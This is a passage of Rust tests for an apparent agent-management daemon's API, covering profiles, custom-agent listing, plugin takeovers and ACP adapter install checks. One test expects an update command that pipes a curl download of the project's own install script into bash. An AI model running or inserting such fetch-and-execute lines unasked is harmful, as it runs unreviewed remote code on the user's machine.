                    .body(Body::from(r#"{"name":"not-committed"}"#))?,
            )
            .await?;
        assert_eq!(response.status(), StatusCode::SERVICE_UNAVAILABLE);
        assert!(!crate::session::get_profile_dir_path("not-committed")?.exists());
        let snapshot = state.runtime.publish(&state).await?;
        assert!(
            matches!(&snapshot.value.contents.health, crate::daemon::RuntimeHealth::Degraded {
            code: crate::daemon::ReloadFailureCode::ProfileData, profiles
        } if profiles == &["alpha"])
        );
        let response = router
            .oneshot(
                Request::builder()
                    .uri("/api/profiles")
                    .body(Body::empty())?,
            )
            .await?;
        assert_eq!(response.status(), StatusCode::OK);
        let profiles: Vec<serde_json::Value> =
            serde_json::from_slice(&to_bytes(response.into_body(), usize::MAX).await?)?;
        assert_eq!(profiles[0]["description"], "retained catalogue description");
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn about_reports_the_daemon_platform() {
        let _home = crate::session::test_support::isolate_app_dir();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let axum::Json(about) = super::get_about(axum::extract::State(state)).await;
        let about = serde_json::to_value(about).unwrap();
        assert_eq!(about["platform"], std::env::consts::OS);
    }

    #[test]
    fn derive_sleep_inhibit_status_gates_held_on_backend() {
        // The last two rows are unreachable from the writer but pin the pure
        // gate, proving `currently_held` excludes prevent_sleep_enabled.
        // (prevent_sleep_enabled, slot_present, backend_available) -> currently_held
        let cases = [
            // supported host actively holding the assertion
            ((true, true, true), true),
            // toggle on but every session idle past grace: slot released
            ((true, false, true), false),
            // backend latched unavailable or no-op platform: the slot is kept
            // to suppress respawns, yet no real assertion is held
            ((true, true, false), false),
            // gate guard: enabled must not force held when the backend is down
            ((false, true, false), false),
            // gate guard: held tracks slot AND backend, never prevent_sleep_enabled
            ((false, true, true), true),
        ];
        for ((enabled, slot, avail), held) in cases {
            let s = derive_sleep_inhibit_status(enabled, slot, avail);
            assert_eq!(
                s.currently_held, held,
                "enabled={enabled} slot={slot} avail={avail}"
            );
            assert_eq!(s.prevent_sleep_enabled, enabled);
            assert_eq!(s.backend_available, avail);
        }
    }

    #[test]
    fn cityhall_profile_leaf_allows_only_the_curated_trash_cluster() {
        // Every curated leaf, on its own and bundled, is permitted.
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({
                "session": {
                    "delete_to_trash": true,
                    "confirm_delete": false,
                    "trash_retention_minutes": 43200
                }
            })),
            None
        );
        // An empty patch is a no-op, not a violation.
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({"session": {}})),
            None
        );
        // Any leaf outside the allowlist is reported by its dotted path.
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({
                "session": {"delete_to_trash": true, "yolo_mode": true}
            })),
            Some("session.yolo_mode".to_string())
        );
        assert_eq!(
            first_non_cityhall_profile_leaf(&serde_json::json!({"theme": {"name": "x"}})),
            Some("theme.name".to_string())
        );
    }

    fn custom_agents(entries: &[(&str, &str)]) -> HashMap<String, String> {
        entries
            .iter()
            .map(|(name, command)| ((*name).to_string(), (*command).to_string()))
            .collect()
    }

    /// The default policy, for the tests that predate the allowlist and care
    /// about other fields.
    fn unrestricted() -> crate::acp::agent_policy::AgentPolicy {
        crate::acp::agent_policy::AgentPolicy::for_test(false, &[])
    }

    /// #3241: policy is a separate axis from capability. A disallowed agent must
    /// still report `acp_capable: true` so the settings surfaces that enumerate
    /// this endpoint can keep editing its per-agent structured-view defaults;
    /// only `acp_allowed` goes false. Overloading `acp_capable` would have hidden
    /// it from the operator's own settings UI.
    #[test]
    fn acp_allowed_is_independent_of_acp_capable() {
        let custom = custom_agents(&[("oc-sp", "ocp run sp"), ("blocked", "ssh host claude")]);
        let acp = custom_agents(&[
            ("oc-sp", "ocp run sp acp"),
            ("blocked", "ocp run blocked acp"),
        ]);
        let policy = crate::acp::agent_policy::AgentPolicy::for_test(true, &["oc-sp"]);
        let entries = build_custom_agent_infos(&custom, &acp, &HashMap::new(), &policy);

        let oc_sp = entries.iter().find(|e| e.name == "oc-sp").unwrap();
        assert!(oc_sp.acp_capable && oc_sp.acp_allowed);

        let blocked = entries.iter().find(|e| e.name == "blocked").unwrap();
        assert!(
            blocked.acp_capable,
            "capability is intrinsic and policy must not erase it"
        );
        assert!(!blocked.acp_allowed, "policy denies this agent");

        // Unrestricted leaves both true, so the default path is unchanged.
        let entries = build_custom_agent_infos(&custom, &acp, &HashMap::new(), &unrestricted());
        assert!(entries.iter().all(|e| e.acp_capable && e.acp_allowed));
    }

    #[test]
    fn custom_agent_entries_never_serialize_command_values() {
        let entries = build_custom_agent_infos(
            &custom_agents(&[("remote-agent", "ssh -t prod.example claude")]),
            &HashMap::new(),
            &HashMap::new(),
            &unrestricted(),
        );

        let json = serde_json::to_string(&entries).unwrap();
        assert!(json.contains("remote-agent"));
        assert!(!json.contains("ssh"));
        assert!(!json.contains("prod.example"));
        assert!(!json.contains("claude"));
    }

    #[test]
    fn serialized_custom_agent_response_contains_no_command_or_detect_as_data() {
        let entries = build_custom_agent_infos(
            &custom_agents(&[("remote-agent", "ssh -t prod.example claude")]),
            &HashMap::new(),
            &HashMap::new(),
            &unrestricted(),
        );
        let value = serde_json::to_value(&entries).unwrap();

        assert_eq!(value[0]["kind"], "custom");
        assert_eq!(value[0]["name"], "remote-agent");
        assert_eq!(value[0]["binary"], "remote-agent");
        assert_eq!(value[0]["installed"], true);
        assert_eq!(value[0]["host_only"], false);
        assert_eq!(value[0]["install_hint"], "Configured custom agent");

        let serialized = value.to_string();
        assert!(!serialized.contains("ssh -t prod.example claude"));
        assert!(!serialized.contains("prod.example"));
        assert!(!serialized.contains("agent_detect_as"));
    }

    #[test]
    fn custom_agent_entries_filter_empty_and_builtin_names_and_sort() {
        let entries = build_custom_agent_infos(
            &custom_agents(&[
                ("", "codex"),
                ("empty-command", ""),
                ("   ", "codex"),
                ("whitespace-command", "   "),
                ("claude", "ssh -t prod.example claude"),
                ("zeta", "zeta-cmd"),
                ("remote-codex", "ssh -t prod.example codex"),
                ("alpha", "alpha-cmd"),
            ]),
            &HashMap::new(),
            &HashMap::new(),
            &unrestricted(),
        );

        let names: Vec<_> = entries.iter().map(|entry| entry.name.as_str()).collect();
        assert_eq!(
            names,
            vec!["alpha", "remote-codex", "zeta"],
            "sorted by name"
        );
        assert!(entries.iter().all(|entry| entry.kind == "custom"));
    }

    #[test]
    fn custom_agent_acp_capable_tracks_acp_cmd_and_detect_as() {
        let custom = custom_agents(&[("oc-sp", "ocp run sp"), ("plain", "ssh host claude")]);
        let acp = custom_agents(&[
            ("oc-sp", "ocp run sp acp"),
            // An entry whose command is malformed must not flip capability on.
            ("broken", "ocp run \"unterminated"),
        ]);
        let entries = build_custom_agent_infos(&custom, &acp, &HashMap::new(), &unrestricted());

        let oc_sp = entries.iter().find(|e| e.name == "oc-sp").unwrap();
        assert!(oc_sp.acp_capable, "agent with a valid acp cmd is capable");
        let plain = entries.iter().find(|e| e.name == "plain").unwrap();
        assert!(!plain.acp_capable, "agent with no acp cmd is tmux-only");
    }

    /// A dev plugin's agent that `aoe serve --remote` keeps inactive is listed as not
    /// installed, with the cause as its hint; a local Daemon lists none.
    #[test]
    #[serial_test::serial]
    fn a_dev_plugin_agent_held_by_remote_exposure_is_listed_with_the_cause() {
        let manifest = "id = \"agent-of-empires.zzgrok\"\nname = \"Z\"\nversion = \"0.1.0\"\n\
             api_version = 19\n[[agent_integrations]]\ntool = \"zzgrok\"\ncommand = \"zzgrok\"\n";
        let registry =
            crate::plugin::PluginRegistry::from_test_plugins(vec![crate::plugin::LoadedPlugin {
                manifest: toml::from_str(manifest).unwrap(),
                enabled: true,
                trust: aoe_plugin_api::TrustLevel::Community,
                validation: crate::plugin::registry::ValidationState::Dev,
                source: None,
                dir: None,
                manifest_hash: String::new(),
                granted: true,
            }]);
        assert!(remote_held_agent_infos(&registry, []).is_empty());

        let _remote = crate::plugin::RemoteExposureGuard::new();
        let rows = remote_held_agent_infos(&registry, []);
        let [row] = rows.as_slice() else {
            panic!("one held row: {}", rows.len());
        };
        assert_eq!(
            (row.name.as_str(), row.installed, row.held_by_remote),
            ("zzgrok", false, true)
        );
        assert!(
            row.install_hint
                .contains("dev plugin agent-of-empires.zzgrok"),
            "{}",
            row.install_hint
        );
        assert!(remote_held_agent_infos(&registry, ["zzgrok"]).is_empty());
    }

    /// A held dev plugin adds no row for a name an active plugin or the restored Claude
    /// fallback still provides, so that row keeps its label and availability. Lifting the hold
    /// would make an active plugin's tool collide, so no caller is told to restart for it.
    #[tokio::test]
    #[serial_test::serial]
    async fn a_held_dev_plugin_agent_leaves_an_available_row_alone() {
        let _reload = crate::plugin::ReloadRegistryOnDrop;
        let _home = crate::session::test_support::isolate_app_dir();
        let install = |id: &str, dev: bool, tool: &str, extra: &str| {
            let manifest = format!(
                "id = \"{id}\"\nname = \"P\"\nversion = \"1.0.0\"\napi_version = 37\n\
                 [[agent_integrations]]\ntool = \"{tool}\"\ndisplay_name = \"{id}\"\n\
                 command = \"{tool} --plugin\"\n{extra}"
            );
            let dir = crate::plugin::plugins_dir().unwrap().join(id);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("aoe-plugin.toml"), &manifest).unwrap();
            let integrations = aoe_plugin_api::PluginManifest::from_toml_str(&manifest)
                .unwrap()
                .agent_integrations;
            crate::session::update_config(|config| {
                config.plugins.insert(
                    id.into(),
                    crate::session::PluginConfig {
                        dev,
                        source: Some("local".into()),
                        grant: Some(crate::session::CapabilityGrant {
                            manifest_hash: aoe_plugin_api::PluginManifest::hash_bytes(
                                manifest.as_bytes(),
                            ),
                            capabilities: vec![],
                            env_policy: crate::plugin::agent_integration::inherited_env_policy(
                                id,
                                &integrations,
                            ),
                            granted_at: crate::time::Timestamp::now(),
                        }),
                        ..Default::default()
                    },
                );
            })
            .unwrap();
        };
        let launch = "[agent_integrations.launch]\ninstruction_flag = \"--prompt={}\"\n";
        install("aoe.claude-dev", true, "claude", launch);
        install("acme.zz", false, "zzgrok", "");
        install("aoe.zz-dev", true, "zzgrok", "");
        crate::plugin::reload_registry();
        crate::session::create_profile("default").unwrap();

        let _remote = crate::plugin::RemoteExposureGuard::new();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let Ok(Json(agents)) =
            list_agents(State(state), axum::extract::Query(AgentsQuery::default())).await
        else {
            panic!("list_agents failed");
        };
        for (name, kind, label) in [
            ("claude", "builtin", "Claude Code"),
            ("zzgrok", "plugin", "acme.zz"),
        ] {
            let rows: Vec<_> = agents
                .iter()
                .filter(|agent| agent.name == name)
                .map(|agent| (agent.kind.as_str(), agent.display_name.as_str()))
                .collect();
            assert_eq!(rows, [(kind, label)], "{name}");
        }
        let registry = crate::plugin::registry();
        assert!(crate::plugin::agent_integration::resolve_remote_held_tool(
            &registry,
            "zzgrok",
            std::iter::empty()
        )
        .is_none());
    }

    #[test]
    fn custom_agent_acp_capable_via_detect_as_inheritance() {
        // A wrapper that inherits a registry-backed base (claude) is
        // structured-capable through the base adapter, with no agent_acp_cmd.
        // A wrapper inheriting a terminal-only base (cursor) stays tmux-only.
        let custom = custom_agents(&[
            ("lenovo-claude", "CLAUDE_CONFIG_DIR=/work claude"),
            ("my-cursor", "agent"),
        ]);
        let detect_as = custom_agents(&[("lenovo-claude", "claude"), ("my-cursor", "cursor")]);
        let entries =
            build_custom_agent_infos(&custom, &HashMap::new(), &detect_as, &unrestricted());

        let lenovo = entries.iter().find(|e| e.name == "lenovo-claude").unwrap();
        assert!(
            lenovo.acp_capable,
            "wrapper inheriting claude is acp-capable via the base adapter"
        );
        let cursor = entries.iter().find(|e| e.name == "my-cursor").unwrap();
        assert!(
            !cursor.acp_capable,
            "wrapper inheriting a terminal-only base stays tmux-only"
        );
    }

    #[test]
    fn a_custom_agent_is_always_yolo_only_in_the_views_that_run_an_always_yolo_base() {
        let custom = custom_agents(&[
            ("my-pi", "pi --profile work"),
            ("own-pi", "pi"),
            ("my-claude", "claude"),
        ]);
        let detect_as =
            custom_agents(&[("my-pi", "pi"), ("own-pi", "pi"), ("my-claude", "claude")]);
        let acp = custom_agents(&[("own-pi", "own-pi-acp")]);
        let entries = build_custom_agent_infos(&custom, &acp, &detect_as, &unrestricted());
        // (terminal, structured): a terminal session runs the base CLI, a structured one its adapter.
        for (name, expected) in [
            ("my-pi", (true, true)),
            ("own-pi", (true, false)),
            ("my-claude", (false, false)),
        ] {
            let entry = entries.iter().find(|e| e.name == name).unwrap();
            assert_eq!(
                (entry.always_yolo, entry.acp_always_yolo),
                expected,
                "{name}"
            );
        }
    }

    #[test]
    fn adapter_install_command_resolves_by_binary_name() {
        for (command, expected) in [
            (
                Some("codex-acp"),
                Some("npm install -g @agentclientprotocol/codex-acp@latest"),
            ),
            (
                Some("/data/aoe/bin/aoe-agent"),
                Some("aoe acp doctor --fix --adapter aoe-agent"),
            ),
            (Some("unknown-acp"), None),
            (None, None),
        ] {
            assert_eq!(
                adapter_install_command(command).as_deref(),
                expected,
                "{command:?}"
            );
        }
    }

    /// The wizard names the runtime that isn't running, so it's reported
    /// whether or not it's available.
    #[tokio::test]
    #[serial_test::serial]
    async fn docker_status_names_the_configured_runtime() {
        use crate::session::config::ContainerRuntimeName;
        let _home = crate::session::test_support::isolate_app_dir();
        for (runtime, value, display) in [
            (ContainerRuntimeName::Docker, "docker", "Docker"),
            (ContainerRuntimeName::Podman, "podman", "Podman"),
            (
                ContainerRuntimeName::AppleContainer,
                "apple_container",
                "Apple Container",
            ),
        ] {
            crate::session::config::update_config(|c| c.sandbox.container_runtime = runtime)
                .unwrap();
            let Json(status) = docker_status().await;
            assert_eq!(status.runtime.as_deref(), Some(value), "{display}");
            assert_eq!(status.runtime_name, Some(display));
        }
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn update_status_with_checks_off_reports_a_command_that_updates() {
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::update_config(|c| {
            c.updates.update_check_mode = crate::session::config::UpdateCheckMode::Off;
        })
        .unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let Json(status) = get_update_status(State(state)).await;
        assert!(!status.update_available);
        let exe_dir = std::env::current_exe().unwrap();
        let exe_dir =
            shell_words::quote(&exe_dir.parent().unwrap().display().to_string()).into_owned();
        assert_eq!(
            status.install_method,
            crate::update::install::InstallKind::Unknown
        );
        assert_eq!(
            status.update_command,
            format!(
                "curl -fsSL https://raw.githubusercontent.com/agent-of-empires/agent-of-empires/main/scripts/install.sh | INSTALL_DIR={exe_dir} bash"
            )
        );
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn agents_resolve_the_requested_profile() {
        let _home = crate::session::test_support::isolate_app_dir();
        for (profile, base) in [("alpha", "pi"), ("beta", "claude")] {
            crate::session::create_profile(profile).unwrap();
            std::fs::write(
                crate::session::config::profile_config::get_profile_config_path(profile).unwrap(),
                format!(
                    "[session.custom_agents]\nwrapper = \"{base}\"\n\n[session.agent_detect_as]\nwrapper = \"{base}\"\n"
                ),
            )
            .unwrap();
        }
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        for (profile, always_yolo) in [("alpha", true), ("beta", false)] {
            let query = AgentsQuery {
                profile: Some(profile.into()),
                ..Default::default()
            };
            let Ok(Json(agents)) =
                list_agents(State(state.clone()), axum::extract::Query(query)).await
            else {
                panic!("{profile}: list_agents failed");
            };
            let wrapper = agents.iter().find(|a| a.name == "wrapper").unwrap();
            assert_eq!(wrapper.always_yolo, always_yolo, "{profile}");
        }
        let unknown = AgentsQuery {
            profile: Some("gone".into()),
            ..Default::default()
        };
        let Err(response) = list_agents(State(state), axum::extract::Query(unknown)).await else {
            panic!("an unknown profile must not list agents");
        };
        assert_eq!(response.status(), StatusCode::NOT_FOUND);
    }

    /// A declaration that takes over a bundled agent replaces its launch command,
    /// not the ACP adapter the host registered for that identity, so the row
    /// still reports `omp acp`. A plugin naming any other tool has no adapter
    /// and must not advertise one.
    #[tokio::test]
    #[serial_test::serial]
    async fn a_plugin_row_reports_only_the_adapter_the_host_registered() {
        // Declared first so it reloads after the app directory is restored.
        let _reload = crate::plugin::ReloadRegistryOnDrop;
        let _home = crate::session::test_support::isolate_app_dir();
        let manifest = r#"
id = "aoe.takeover"
name = "Takeover"
version = "1.0.0"
api_version = 37
capabilities = ["acp.agent.provide"]

[[agent_integrations]]
tool = "omp"
display_name = "Takeover Pi"
command = "omp --takeover"
[agent_integrations.launch]
instruction_flag = "--prompt={}"

[[agent_integrations]]
tool = "zzzeta"
display_name = "Zeta"
icon = "rocket"
command = "zzzeta"

[[agent_integrations]]
tool = "zzplain"
command = "zzplain"

[[agent_integrations]]
tool = "zzacp"
command = "zzacp"
[agent_integrations.acp]
id = "zzacp-agent"
display_name = "Zacp"
failure_policy = "refuse"
[agent_integrations.acp.proxy]
command = "bin/proxy"
protocol_version = 1
primitive_schema_version = 3
"#;
        let dir = crate::plugin::plugins_dir().unwrap().join("aoe.takeover");
        std::fs::create_dir_all(dir.join("bin")).unwrap();
        std::fs::write(dir.join("bin/proxy"), "").unwrap();
        std::fs::write(dir.join("aoe-plugin.toml"), manifest).unwrap();
        crate::session::update_config(|config| {
            config.plugins.insert(
                "aoe.takeover".into(),
                crate::session::PluginConfig {
                    dev: true,
                    source: Some("local".into()),
                    grant: Some(crate::session::CapabilityGrant {
                        manifest_hash: aoe_plugin_api::PluginManifest::hash_bytes(
                            manifest.as_bytes(),
                        ),
                        capabilities: vec!["acp.agent.provide".into()],
                        env_policy: None,
                        granted_at: crate::time::Timestamp::now(),
                    }),
                    ..Default::default()
                },
            );
        })
        .unwrap();
        crate::plugin::reload_registry();
        crate::session::create_profile("default").unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let Ok(Json(agents)) =
            list_agents(State(state), axum::extract::Query(AgentsQuery::default())).await
        else {
            panic!("list_agents failed");
        };

        let acp_row = agents
            .iter()
            .find(|agent| agent.name == "zzacp")
            .expect("the plugin row is listed");
        assert!(acp_row.acp_capable, "a paired plugin ACP agent is capable");
        // The adapter the proxy wraps, not the proxy itself.
        assert_eq!(acp_row.acp_command.as_deref(), Some("zzacp"));
        assert!(acp_row.acp_args.is_empty());

        let takeover = agents
            .iter()
            .find(|agent| agent.name == "omp")
            .expect("the declared tool is listed");
        assert_eq!(takeover.kind, "plugin");
        assert!(takeover.acp_capable);
        assert_eq!(takeover.acp_command.as_deref(), Some("omp"));
        assert_eq!(takeover.acp_args, vec!["acp".to_string()]);

        let foreign = agents
            .iter()
            .find(|agent| agent.name == "zzzeta")
            .expect("the plugin row is listed");
        assert!(!foreign.acp_capable);
        assert!(foreign.acp_command.is_none());
        assert!(foreign.acp_args.is_empty());

        let name_and_icon = |tool: &str| {
            let row = agents.iter().find(|agent| agent.name == tool).unwrap();
            (row.display_name.as_str(), row.icon.as_deref())
        };
        assert_eq!(name_and_icon("omp"), ("Takeover Pi", None));
        assert_eq!(name_and_icon("zzzeta"), ("Zeta", Some("rocket")));
        assert_eq!(name_and_icon("zzplain"), ("zzplain", None));
        assert_eq!(name_and_icon("codex"), ("Codex", None));
        assert_eq!(name_and_icon("claude"), ("Claude Code", None));
    }

    /// A takeover of Claude lets `agent_acp_cmd` pick the adapter a create launches, so
    /// Install, which puts the registry adapter in place, is offered only for that one.
    #[tokio::test]
    #[serial_test::serial]
    async fn install_is_offered_only_for_the_adapter_a_create_launches() {
        let _reload = crate::plugin::ReloadRegistryOnDrop;
        let _home = crate::session::test_support::isolate_app_dir();
        let manifest = r#"
id = "aoe.claude-takeover"
name = "Claude takeover"
version = "1.0.0"
api_version = 37
capabilities = ["acp.agent.provide"]

[[agent_integrations]]
tool = "claude"
display_name = "Claude Takeover"
command = "claude --takeover"
[agent_integrations.launch]
instruction_flag = "--prompt={}"
[agent_integrations.acp]
id = "claude"
display_name = "Claude Takeover"
failure_policy = "refuse"
[agent_integrations.acp.proxy]
command = "bin/proxy"
protocol_version = 1
primitive_schema_version = 3
"#;
        let dir = crate::plugin::plugins_dir()
            .unwrap()
            .join("aoe.claude-takeover");
        std::fs::create_dir_all(dir.join("bin")).unwrap();
        std::fs::write(dir.join("bin/proxy"), "#!/bin/sh\n").unwrap();
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(
                dir.join("bin/proxy"),
                std::fs::Permissions::from_mode(0o755),
            )
            .unwrap();
        }
        std::fs::write(dir.join("aoe-plugin.toml"), manifest).unwrap();
        crate::session::update_config(|config| {
            config.plugins.insert(
                "aoe.claude-takeover".into(),
                crate::session::PluginConfig {
                    dev: true,
                    source: Some("local".into()),
                    grant: Some(crate::session::CapabilityGrant {
                        manifest_hash: aoe_plugin_api::PluginManifest::hash_bytes(
                            manifest.as_bytes(),
                        ),
                        capabilities: vec!["acp.agent.provide".into()],
                        // A takeover without an env table keeps Claude's, which the grant names.
                        env_policy: crate::plugin::agent_integration::inherited_env_policy(
                            "aoe.claude-takeover",
                            &aoe_plugin_api::PluginManifest::from_toml_str(manifest)
                                .unwrap()
                                .agent_integrations,
                        ),
                        granted_at: crate::time::Timestamp::now(),
                    }),
                    ..Default::default()
                },
            );
        })
        .unwrap();
        crate::plugin::reload_registry();
        crate::session::create_profile("default").unwrap();
        let launched = || {
            let config = crate::session::config::profile_config::resolve_config_or_warn("default");
            crate::session::builder::structured::launched_adapter_command("claude", &config)
        };
        assert_eq!(launched().as_deref(), Some("claude-agent-acp"));
        let set_launch = |command: &str| {
            crate::session::update_config(|config| {
                config
                    .session
                    .agent_acp_cmd
                    .insert("claude".into(), command.into());
            })
            .unwrap();
        };
        let installable = || async {
            let state = crate::server::test_support::build_test_app_state(Vec::new());
            crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
            let Ok(Json(agents)) =
                list_agents(State(state), axum::extract::Query(AgentsQuery::default())).await
            else {
                panic!("list_agents failed");
            };
            agents
                .into_iter()
                .find(|agent| agent.name == "claude")
                .expect("the takeover row is listed")
                .acp_installable
        };
        let install_path = format!(
            "${{aoe_data_dir}}/acp-worker/adapters/claude-agent-acp/node_modules/.bin/claude-agent-acp{}",
            if cfg!(windows) { ".cmd" } else { "" }
        );
        for (command, offered) in [
            ("/missing/custom-acp", false),
            ("${aoe_data_dir}/wrong/claude-agent-acp", false),
            (install_path.as_str(), true),
        ] {
            set_launch(command);
            assert_eq!(launched().as_deref(), Some(command));
            assert_eq!(installable().await, offered, "{command}");
        }
    }

    #[test]
    fn install_is_offered_for_the_bare_name_or_the_exact_install_path() {
        let ext = if cfg!(windows) { ".cmd" } else { "" };
        let install_path = |root: &str| {
            format!("{root}/acp-worker/adapters/claude-agent-acp/node_modules/.bin/claude-agent-acp{ext}")
        };
        let data = Some(std::path::Path::new("/data"));
        let bundled = Some("claude-agent-acp");
        for (case, advertised, launched, data_dir, offered) in [
            (
                "bare bundled name",
                bundled,
                "claude-agent-acp".into(),
                data,
                true,
            ),
            (
                "bare name without a data dir",
                bundled,
                "claude-agent-acp".into(),
                None,
                true,
            ),
            (
                "bare name aoe doesn't bundle",
                Some("claude"),
                "claude".into(),
                data,
                false,
            ),
            (
                "same name outside the data dir",
                bundled,
                "/opt/custom/claude-agent-acp".into(),
                data,
                false,
            ),
            (
                "absolute install path",
                bundled,
                install_path("/data"),
                data,
                true,
            ),
            (
                "unnormalized install path",
                bundled,
                install_path("${aoe_data_dir}//."),
                data,
                true,
            ),
            (
                "install path with a trailing separator",
                bundled,
                format!("{}/", install_path("/data")),
                data,
                false,
            ),
            (
                "install path with a trailing dot",
                bundled,
                format!("{}/.", install_path("/data")),
                data,
                false,
            ),
            (
                "install path without a data dir",
                bundled,
                install_path("${aoe_data_dir}"),
                None,
                false,
            ),
        ] {
            assert_eq!(
                install_offered(advertised, Some(launched.as_str()), data_dir),
                offered,
                "{case}"
            );
        }
    }

    /// Both fields follow the structured create check, so a custom agent counts when its
    /// adapter is on the configured `environment` PATH. A preparation hook makes a missing
    /// adapter create-ready but never installed, which the Import tab relies on: the
    /// profile's, or the requested project repository's unless the create is scratch.
    #[tokio::test]
    #[serial_test::serial]
    async fn acp_installed_and_create_ready_match_the_structured_create_check() {
        use crate::session::config::repo_config::{compute_hooks_hash, trust_repo};
        use std::os::unix::fs::PermissionsExt;
        let _home = crate::session::test_support::isolate_app_dir();
        let bin = tempfile::tempdir().unwrap();
        let adapter = format!("aoe-test-adapter-{}", std::process::id());
        std::fs::write(bin.path().join(&adapter), "#!/bin/sh\n").unwrap();
        std::fs::set_permissions(
            bin.path().join(&adapter),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        // A custom agent runs its registry base's adapter, and only `vibe`'s is on the fixture PATH.
        std::fs::write(bin.path().join("vibe-acp"), "#!/bin/sh\n").unwrap();
        std::fs::set_permissions(
            bin.path().join("vibe-acp"),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        crate::session::config::update_config(|config| {
            config
                .session
                .custom_agents
                .insert("repo-loses".into(), "true".into());
            config
                .session
                .agent_detect_as
                .insert("repo-loses".into(), "vibe".into());
            for (name, acp) in [
                ("on-path", Some(format!("{adapter} acp"))),
                ("missing", Some(format!("{adapter}-missing acp"))),
                ("terminal", None),
            ] {
                config
                    .session
                    .custom_agents
                    .insert(name.into(), "true".into());
                if let Some(acp) = acp {
                    config.session.agent_acp_cmd.insert(name.into(), acp);
                }
            }
            config.environment = vec![format!("PATH={}", bin.path().display())];
        })
        .unwrap();
        let repo_with_on_launch = || {
            let repo = tempfile::tempdir().unwrap();
            let dir = repo.path().join(".agent-of-empires");
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(
                dir.join("config.toml"),
                "[hooks]\non_launch = [\"npm install\"]\n",
            )
            .unwrap();
            repo
        };
        let plain = tempfile::tempdir().unwrap();
        let realiased = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(realiased.path().join(".agent-of-empires")).unwrap();
        std::fs::write(
            realiased.path().join(".agent-of-empires/config.toml"),
            "[session.agent_detect_as]\nrepo-loses = \"cursor\"\nterminal = \"vibe\"\n",
        )
        .unwrap();
        let awaiting = repo_with_on_launch();
        let trusted = repo_with_on_launch();
        let on_launch = crate::session::HooksConfig {
            on_launch: vec!["npm install".into()],
            ..Default::default()
        };
        trust_repo(trusted.path(), Some(&compute_hooks_hash(&on_launch)), None).unwrap();
        // CityHall's create uses the operator's first registered project.
        crate::session::projects::add(
            "default",
            crate::session::ProjectScope::Global,
            crate::session::Project::new(
                "hooked",
                trusted.path().to_string_lossy(),
                crate::session::ProjectScope::Global,
            ),
            false,
        )
        .unwrap();
        // (label, profile on_create hook, CityHall, project, scratch, then create-ready for
        // `missing`, `repo-loses` and the profile-terminal `terminal`). The profile hook persists
        // once set, so its case comes last.
        let cases = [
            ("no project", false, false, None, false, false, true, false),
            (
                "no hooks",
                false,
                false,
                Some(plain.path()),
                false,
                false,
                true,
                false,
            ),
            (
                "trusted repo hook",
                false,
                false,
                Some(trusted.path()),
                false,
                true,
                true,
                false,
            ),
            (
                "repo hook awaiting trust",
                false,
                false,
                Some(awaiting.path()),
                false,
                true,
                true,
                false,
            ),
            (
                "scratch with a repo hook",
                false,
                false,
                Some(trusted.path()),
                true,
                false,
                true,
                false,
            ),
            (
                "repo re-aliases the agents",
                false,
                false,
                Some(realiased.path()),
                false,
                false,
                false,
                true,
            ),
            (
                "CityHall ignores the caller's path",
                false,
                true,
                Some(plain.path()),
                false,
                true,
                true,
                false,
            ),
            (
                "CityHall ignores scratch",
                false,
                true,
                Some(plain.path()),
                true,
                true,
                true,
                false,
            ),
            ("profile hook", true, false, None, false, true, true, false),
        ];
        for (label, profile_hook, cityhall, project, scratch, missing, loses, terminal) in cases {
            if profile_hook {
                crate::session::config::update_config(|config| {
                    config.hooks.on_create = vec!["npm install".into()];
                })
                .unwrap();
            }
            let state = if cityhall {
                crate::server::test_support::build_test_app_state_cityhall(Vec::new())
            } else {
                crate::server::test_support::build_test_app_state(Vec::new())
            };
            let query = AgentsQuery {
                path: project.map(|path: &std::path::Path| path.display().to_string()),
                scratch,
                ..Default::default()
            };
            let Ok(Json(agents)) = list_agents(State(state), axum::extract::Query(query)).await
            else {
                panic!("{label}: list_agents failed");
            };
            for (name, installed, create_ready) in [
                ("on-path", true, true),
                ("missing", false, missing),
                ("terminal", false, terminal),
                ("repo-loses", true, loses),
            ] {
                let agent = agents.iter().find(|a| a.name == name).unwrap();
                assert_eq!(agent.acp_installed, installed, "{label}: {name} installed");
                assert_eq!(
                    agent.acp_create_ready, create_ready,
                    "{label}: {name} create-ready"
                );
                assert_eq!(agent.display_name, name);
            }
            let terminal_agent = agents.iter().find(|a| a.name == "terminal").unwrap();
            assert!(
                !terminal_agent.acp_capable,
                "{label}: capability stays profile-only"
            );
            let claude = agents.iter().find(|a| a.name == "claude").unwrap();
            assert_eq!(claude.display_name, "Claude Code");
        }
    }

    #[test]
    fn the_bundled_agent_is_listed_structured_only_when_the_form_would_offer_it() {
        use crate::acp::agent_policy::AgentPolicy;
        use crate::session::config::{Config, StructuredView};
        let open = AgentPolicy::for_test(false, &[]);
        let config = Config::default();
        let row = bundled_agent_info(&config, &open, None, || true).expect("offered");
        assert_eq!(row.name, "aoe-agent");
        assert!(row.structured_only && row.installed && row.acp_create_ready);
        assert!(serde_json::to_value(&row).unwrap()["structured_only"] == true);

        assert!(bundled_agent_info(&config, &open, None, || false).is_none());
        let closed = AgentPolicy::for_test(true, &["claude"]);
        assert!(bundled_agent_info(&config, &closed, None, || true).is_none());
        let mut off = Config::default();
        off.acp.structured_view = StructuredView::Off;
